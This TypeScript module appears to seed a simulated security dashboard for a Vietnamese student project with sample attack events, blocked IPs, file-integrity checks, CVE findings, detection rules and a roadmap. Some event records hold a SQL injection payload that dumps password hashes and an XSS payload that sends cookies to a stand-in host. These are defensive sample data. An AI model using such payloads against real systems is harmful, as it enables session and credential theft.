import crypto from 'node:crypto';
import type {
  AttackEvent,
  BlockedIpEntry,
  DetectionRule,
  FimFileEntry,
  RoadmapTask,
  TrafficPoint,
  VulnFinding,
  WhitelistEntry,
} from '../../src/types.ts';

export interface PersistedState {
  events: AttackEvent[];
  blockedIps: BlockedIpEntry[];
  whitelist: WhitelistEntry[];
  fimFiles: FimFileEntry[];
  vulns: VulnFinding[];
  rules: DetectionRule[];
  trafficSeries: TrafficPoint[];
  roadmap: RoadmapTask[];
}

function sha256(input: string): string {
  return crypto.createHash('sha256').update(input).digest('hex');
}

function minutesAgoIso(mins: number): string {
  return new Date(Date.now() - mins * 60_000).toISOString();
}

function minutesFromNowIso(mins: number): string {
  return new Date(Date.now() + mins * 60_000).toISOString();
}

export function formatClock(date: Date): string {
  return date.toLocaleTimeString('vi-VN', {
    hour12: false,
    hour: '2-digit',
    minute: '2-digit',
    second: '2-digit',
  });
}

export function createInitialState(): PersistedState {
  const now = Date.now();
  const trafficSeries: TrafficPoint[] = [];
  for (let i = 9; i >= 0; i -= 1) {
    const t = new Date(now - i * 15_000);
    trafficSeries.push({
      time: formatClock(t),
      normalRps: 0,
      attackRps: 0,
      blockedCount: 0,
    });
  }

  const events: AttackEvent[] = [
    {
      id: 'EVT-9042',
      timestamp: minutesAgoIso(2),
      sourceIp: '185.220.101.44',
      origin: 'Mô phỏng mẫu · DE · ASN205100',
      method: 'POST',
      endpoint: '/api/v1/auth/login',
      attackType: 'Brute-force',
      severity: 'High',
      ruleId: 'RULE-BF-01',
      ruleName: 'Vượt ngưỡng đăng nhập thất bại (Sliding Window)',
      payload: '{"username":"admin","password":"[REDACTED]","attempts_in_60s":18}',
      matchedPattern: 'attempts_in_60s > 10',
      status: 'Blocked',
      autoBlocked: true,
      isSimulated: true,
    },
    {
      id: 'EVT-9041',
      timestamp: minutesAgoIso(6),
      sourceIp: '45.155.205.91',
      origin: 'Mô phỏng mẫu · NL · ASN49870',
      method: 'GET',
      endpoint: '/api/v1/products?category=1',
      attackType: 'SQLi',
      severity: 'Critical',
      ruleId: 'RULE-SQLI-01',
      ruleName: 'Phát hiện mẫu SQL Injection UNION/Boolean',
      payload: "category=1' UNION SELECT username, password_hash FROM users--",
      matchedPattern: 'UNION SELECT',
      status: 'Blocked',
      autoBlocked: true,
      isSimulated: true,
    },
    {
      id: 'EVT-9040',
      timestamp: minutesAgoIso(11),
      sourceIp: '103.21.244.18',
      origin: 'Mô phỏng mẫu · VN · ASN18403',
      method: 'POST',
      endpoint: '/api/v1/comments',
      attackType: 'XSS',
      severity: 'High',
      ruleId: 'RULE-XSS-01',
      ruleName: 'Chặn mã thực thi Reflected/Stored XSS',
      payload: '{"content":"<img src=x onerror=fetch(\'https://evil.test/c?\'+document.cookie)>"}',
      matchedPattern: 'onerror=',
      status: 'Blocked',
      autoBlocked: true,
      isSimulated: true,
    },
    {
      id: 'EVT-9039',
      timestamp: minutesAgoIso(17),
      sourceIp: '91.240.118.172',
      origin: 'Mô phỏng mẫu · RU · ASN208091',
      method: 'GET',
      endpoint: '/api/v1/search',
      attackType: 'DDoS',
      severity: 'Critical',
      ruleId: 'RULE-DDOS-01',
      ruleName: 'Đột biến lưu lượng HTTP Flood (Redis ZSET 10s)',
      payload: 'burst_rate=168 req/10s · user_agent=python-httpx/0.27',
      matchedPattern: 'rps_10s > 120',
      status: 'Blocked',
      autoBlocked: true,
      isSimulated: true,
    },
    {
      id: 'EVT-9038',
      timestamp: minutesAgoIso(25),
      sourceIp: '10.0.4.15',
      origin: 'Mô phỏng mẫu · app-node-01',
      method: 'FS_WRITE',
      endpoint: '/etc/nginx/conf.d/default.conf',
      attackType: 'FIM',
      severity: 'Critical',
      ruleId: 'RULE-FIM-01',
      ruleName: 'Sai lệch mã băm SHA-256 tệp cấu hình nhạy cảm',
      payload: 'baseline_sha256 != current_sha256 (phát hiện thay đổi proxy_pass)',
      matchedPattern: 'SHA256_MISMATCH',
      status: 'Logged',
      autoBlocked: false,
      isSimulated: true,
    },
  ];

  const blockedIps: BlockedIpEntry[] = [
    {
      ip: '185.220.101.44',
      reason: 'Brute-force 18 lần đăng nhập sai / 60s',
      triggerType: 'Auto-Rule',
      attackType: 'Brute-force',
      layer: 'WAF Nginx',
      enforcementStatus: 'simulation_only',
      blockedAt: minutesAgoIso(2),
      expiresAt: minutesFromNowIso(28),
      hitCount: 18,
    },
    {
      ip: '45.155.205.91',
      reason: 'SQL Injection UNION SELECT trên /api/v1/products',
      triggerType: 'Auto-Rule',
      attackType: 'SQLi',
      layer: 'WAF Nginx',
      enforcementStatus: 'simulation_only',
      blockedAt: minutesAgoIso(6),
      expiresAt: minutesFromNowIso(54),
      hitCount: 4,
    },
    {
      ip: '91.240.118.172',
      reason: 'HTTP Flood 168 req / 10s vượt ngưỡng DDoS',
      triggerType: 'Auto-Rule',
      attackType: 'DDoS',
      layer: 'Firewall iptables',
      enforcementStatus: 'simulation_only',
      blockedAt: minutesAgoIso(17),
      expiresAt: minutesFromNowIso(43),
      hitCount: 168,
    },
    {
      ip: '103.21.244.18',
      reason: 'Stored XSS payload tại /api/v1/comments',
      triggerType: 'Auto-Rule',
      attackType: 'XSS',
      layer: 'WAF Nginx',
      enforcementStatus: 'simulation_only',
      blockedAt: minutesAgoIso(11),
      expiresAt: minutesFromNowIso(19),
      hitCount: 2,
    },
  ];

  const whitelist: WhitelistEntry[] = [
    {
      ip: '127.0.0.1',
      label: 'Localhost / Healthcheck nội bộ',
      addedAt: minutesAgoIso(1440),
    },
    {
      ip: '10.0.0.10',
      label: 'Máy quản trị SOC & Giảng viên chấm đồ án',
      addedAt: minutesAgoIso(720),
    },
  ];

  const nginxBase = sha256('server { listen 80; server_name app.local; }');
  const nginxModified = sha256('server { listen 80; server_name app.local; location /debug { proxy_pass http://10.0.0.99; } }');

  const fimFiles: FimFileEntry[] = [
    {
      id: 'FIM-01',
      path: '/etc/nginx/conf.d/default.conf',
      service: 'Nginx WAF Gateway',
      baselineSha256: nginxBase,
      currentSha256: nginxModified,
      lastChecked: minutesAgoIso(1),
      status: 'Modified',
      changedBy: 'uid=1001 (www-data)',
      isSimulated: true,
    },
    {
      id: 'FIM-02',
      path: '/app/backend/app/core/security.py',
      service: 'FastAPI Auth Module',
      baselineSha256: sha256('security.py-baseline-v1'),
      currentSha256: sha256('security.py-baseline-v1'),
      lastChecked: minutesAgoIso(1),
      status: 'Verified',
      isSimulated: true,
    },
    {
      id: 'FIM-03',
      path: '/app/backend/.env.production',
      service: 'Database & Redis Secrets',
      baselineSha256: sha256('env-prod-baseline-v1'),
      currentSha256: sha256('env-prod-baseline-v1'),
      lastChecked: minutesAgoIso(1),
      status: 'Verified',
      isSimulated: true,
    },
    {
      id: 'FIM-04',
      path: '/etc/iptables/rules.v4',
      service: 'Linux Netfilter Firewall',
      baselineSha256: sha256('iptables-rules-v4-baseline'),
      currentSha256: sha256('iptables-rules-v4-baseline'),
      lastChecked: minutesAgoIso(1),
      status: 'Verified',
      isSimulated: true,
    },
  ];

  const vulns: VulnFinding[] = [
    {
      id: 'VULN-01',
      cveId: 'CVE-2024-34064',
      title: 'Jinja2 < 3.1.4 cho phép chèn thuộc tính HTML qua bộ lọc xmlattr',
      component: 'jinja2==3.1.2 (requirements.txt)',
      cvss: 6.1,
      severity: 'Medium',
      remediation: 'Nâng cấp lên jinja2>=3.1.4 và bật autoescape=True mặc định.',
      status: 'Open',
      detectedAt: minutesAgoIso(180),
    },
    {
      id: 'VULN-02',
      cveId: 'CWE-942',
      title: 'Cấu hình CORS cho phép wildcard (*) kèm allow_credentials=True',
      component: 'FastAPI CORSMiddleware (main.py)',
      cvss: 7.5,
      severity: 'High',
      remediation: 'Giới hạn allow_origins theo danh sách domain chính thức của ứng dụng.',
      status: 'Open',
      detectedAt: minutesAgoIso(180),
    },
    {
      id: 'VULN-03',
      cveId: 'CVE-2024-24762',
      title: 'python-multipart < 0.0.7 có nguy cơ ReDoS khi phân tích header Content-Type',
      component: 'python-multipart==0.0.6',
      cvss: 7.5,
      severity: 'High',
      remediation: 'Cập nhật python-multipart>=0.0.9 trong requirements.txt và build lại image.',
      status: 'Mitigated',
      detectedAt: minutesAgoIso(640),
    },
    {
      id: 'VULN-04',
      cveId: 'CWE-200',
      title: 'Nginx đang lộ phiên bản máy chủ qua header Server: nginx/1.24.0',
      component: 'Nginx Reverse Proxy',
      cvss: 4.3,
      severity: 'Low',
      remediation: 'Thêm chỉ thị server_tokens off; trong khối http của nginx.conf.',
      status: 'Open',
      detectedAt: minutesAgoIso(210),
    },
  ];

  const rules: DetectionRule[] = [
    {
      id: 'RULE-SQLI-01',
      name: 'Phát hiện mẫu SQL Injection UNION/Boolean',
      attackType: 'SQLi',
      mechanism: 'URL-Decode + Regex Signature Matcher',
      thresholdText: 'Khớp >= 1 mẫu chữ ký SQLi',
      thresholdValue: 1,
      windowSeconds: 1,
      severity: 'Critical',
      enabled: true,
      autoBlock: true,
      blockTtlMinutes: 60,
      mode: 'enforce',
    },
    {
      id: 'RULE-XSS-01',
      name: 'Chặn mã thực thi Reflected/Stored XSS',
      attackType: 'XSS',
      mechanism: 'HTML Unescape + Script/Event Pattern',
      thresholdText: 'Khớp >= 1 thẻ script / sự kiện on*',
      thresholdValue: 1,
      windowSeconds: 1,
      severity: 'High',
      enabled: true,
      autoBlock: true,
      blockTtlMinutes: 30,
      mode: 'enforce',
    },
    {
      id: 'RULE-BF-01',
      name: 'Vượt ngưỡng đăng nhập thất bại (Sliding Window)',
      attackType: 'Brute-force',
      mechanism: 'Redis ZSET Sliding Window trên /auth/login',
      thresholdText: '> 10 lần thất bại / 60 giây',
      thresholdValue: 10,
      windowSeconds: 60,
      severity: 'High',
      enabled: true,
      autoBlock: true,
      blockTtlMinutes: 30,
      mode: 'enforce',
    },
    {
      id: 'RULE-DDOS-01',
      name: 'Đột biến lưu lượng HTTP Flood (Redis ZSET 10s)',
      attackType: 'DDoS',
      mechanism: 'Redis Sorted Set đếm request/IP',
      thresholdText: '> 120 request / 10 giây',
      thresholdValue: 120,
      windowSeconds: 10,
      severity: 'Critical',
      enabled: true,
      autoBlock: true,
      blockTtlMinutes: 60,
      mode: 'enforce',
    },
    {
      id: 'RULE-FIM-01',
      name: 'Sai lệch mã băm SHA-256 tệp cấu hình nhạy cảm',
      attackType: 'FIM',
      mechanism: 'Python Watchdog + SHA-256 Baseline Diff',
      thresholdText: 'Sai lệch 100% hash so với baseline',
      thresholdValue: 1,
      windowSeconds: 5,
      severity: 'Critical',
      enabled: true,
      autoBlock: false,
      blockTtlMinutes: 0,
      mode: 'enforce',
    },
  ];

  const roadmap: RoadmapTask[] = [
    {
      id: 'RM-1-1',
      phaseId: 'phase-1',
      phaseTitle: 'Giai đoạn 1: Nền tảng & Thu thập Dữ liệu',
      weeks: 'Tuần 1 – 2',
      title: 'Thiết kế lược đồ PostgreSQL, Alembic migration & dựng Docker Compose',
      deliverable: 'Khởi tạo bảng attack_events, blocked_ips, fim_baselines, audit_logs, user_accounts và kết nối SQLAlchemy Async.',
      stackTags: ['FastAPI', 'PostgreSQL', 'Alembic', 'Docker'],
      completed: true,
    },
    {
      id: 'RM-1-2',
      phaseId: 'phase-1',
      phaseTitle: 'Giai đoạn 1: Nền tảng & Thu thập Dữ liệu',
      weeks: 'Tuần 1 – 2',
      title: 'Viết Pure ASGI Middleware thu thập HTTP request, giới hạn body & chặn trước chuyển tiếp',
      deliverable: 'Chuẩn hóa IP proxy tin cậy, chặn O(1) Redis + chữ ký pre-app 403 và hậu kiểm status 401/429.',
      stackTags: ['ASGI Middleware', 'Pydantic v2'],
      completed: true,
    },
    {
      id: 'RM-1-3',
      phaseId: 'phase-1',
      phaseTitle: 'Giai đoạn 1: Nền tảng & Thu thập Dữ liệu',
      weeks: 'Tuần 1 – 2',
      title: 'Xây dựng Daemon FIM theo dõi thư mục cấu hình bằng Watchdog + SHA-256',
      deliverable: 'Quét baseline ban đầu (PendingApproval cho tệp mới), chống symlink thoát root và lock leader Redis đa worker.',
      stackTags: ['Watchdog', 'hashlib.sha256'],
      completed: true,
    },
    {
      id: 'RM-2-1',
      phaseId: 'phase-2',
      phaseTitle: 'Giai đoạn 2: Động cơ Phát hiện Đa lớp',
      weeks: 'Tuần 3 – 4',
      title: 'Cài đặt bộ phát hiện SQLi, XSS, CMDi, Path Traversal & SSRF chống né tránh',
      deliverable: 'Chuẩn hóa 5 vòng URL-decode, Unicode NFKC, HTML unescape, tách comment nội tuyến và hỗ trợ detect_only.',
      stackTags: ['urllib.parse', 'NFKC', 'Rule Engine'],
      completed: true,
    },
    {
      id: 'RM-2-2',
      phaseId: 'phase-2',
      phaseTitle: 'Giai đoạn 2: Động cơ Phát hiện Đa lớp',
      weeks: 'Tuần 3 – 4',
      title: 'Cài đặt Redis ZSET Sliding Window phát hiện Brute-force và DDoS HTTP Flood',
      deliverable: 'Đếm chính xác request/IP trong cửa sổ trượt 10s và 60s kèm danh sách loại trừ endpoint sức khỏe.',
      stackTags: ['redis.asyncio', 'Sorted Set'],
      completed: true,
    },
    {
      id: 'RM-2-3',
      phaseId: 'phase-2',
      phaseTitle: 'Giai đoạn 2: Động cơ Phát hiện Đa lớp',
      weeks: 'Tuần 3 – 4',
      title: 'Tích hợp quét lỗ hổng phụ thuộc (pip-audit) với khóa tổng hợp & last_seen_at',
      deliverable: 'Đồng bộ CVE/PYSEC từ pip-audit, tự chuyển Resolved khi đã vá và chống chạy đồng thời bằng lock.',
      stackTags: ['pip-audit', 'CVE Parser'],
      completed: true,
    },
    {
      id: 'RM-3-1',
      phaseId: 'phase-3',
      phaseTitle: 'Giai đoạn 3: Cảnh báo Thời gian thực, RBAC & Tự động Chặn',
      weeks: 'Tuần 5 – 6',
      title: 'Kết nối Redis Pub/Sub với WebSocket, SSE & bảo mật RBAC/2FA/Audit Log',
      deliverable: 'Xác thực Bearer + ticket WS 1 lần, phân quyền viewer/analyst/admin, khóa tài khoản và nhật ký audit.',
      stackTags: ['WebSocket', 'RBAC', 'TOTP 2FA'],
      completed: true,
    },
    {
      id: 'RM-3-2',
      phaseId: 'phase-3',
      phaseTitle: 'Giai đoạn 3: Cảnh báo Thời gian thực, RBAC & Tự động Chặn',
      weeks: 'Tuần 5 – 6',
      title: 'Xây dựng Firewall/WAF Enforcer kèm Whitelist & Nginx watcher không cần Docker socket',
      deliverable: 'Ghi rule deny tách volume riêng, watcher reload an toàn trong nginx-waf và tự gỡ chặn khi hết TTL.',
      stackTags: ['Nginx WAF', 'Redis TTL', 'Non-root'],
      completed: true,
    },
    {
      id: 'RM-4-1',
      phaseId: 'phase-4',
      phaseTitle: 'Giai đoạn 4: Kiểm thử Tự động, CI & Benchmark',
      weeks: 'Tuần 7 – 8',
      title: 'Hoàn thiện bộ test ma trận payload, regression Express/FastAPI & GitHub Actions CI',
      deliverable: 'Chạy tự động ruff, pytest/unittest, tsc, node test suite và pip-audit/npm-audit trên CI.',
      stackTags: ['pytest', 'node:test', 'GitHub CI'],
      completed: true,
    },
    {
      id: 'RM-4-2',
      phaseId: 'phase-4',
      phaseTitle: 'Giai đoạn 4: Kiểm thử Tự động, CI & Benchmark',
      weeks: 'Tuần 7 – 8',
      title: 'Đo hiệu năng thông lượng bằng scripts/benchmark.py & hoàn thiện tài liệu vận hành',
      deliverable: 'Xuất CSV độ trễ p50/p95/p99, sơ đồ kiến trúc Mermaid và hướng dẫn triển khai production.',
      stackTags: ['httpx', 'Benchmark CSV', 'Docs'],
      completed: true,
    },
  ];

  return {
    events,
    blockedIps,
    whitelist,
    fimFiles,
    vulns,
    rules,
    trafficSeries,
    roadmap,
  };
}
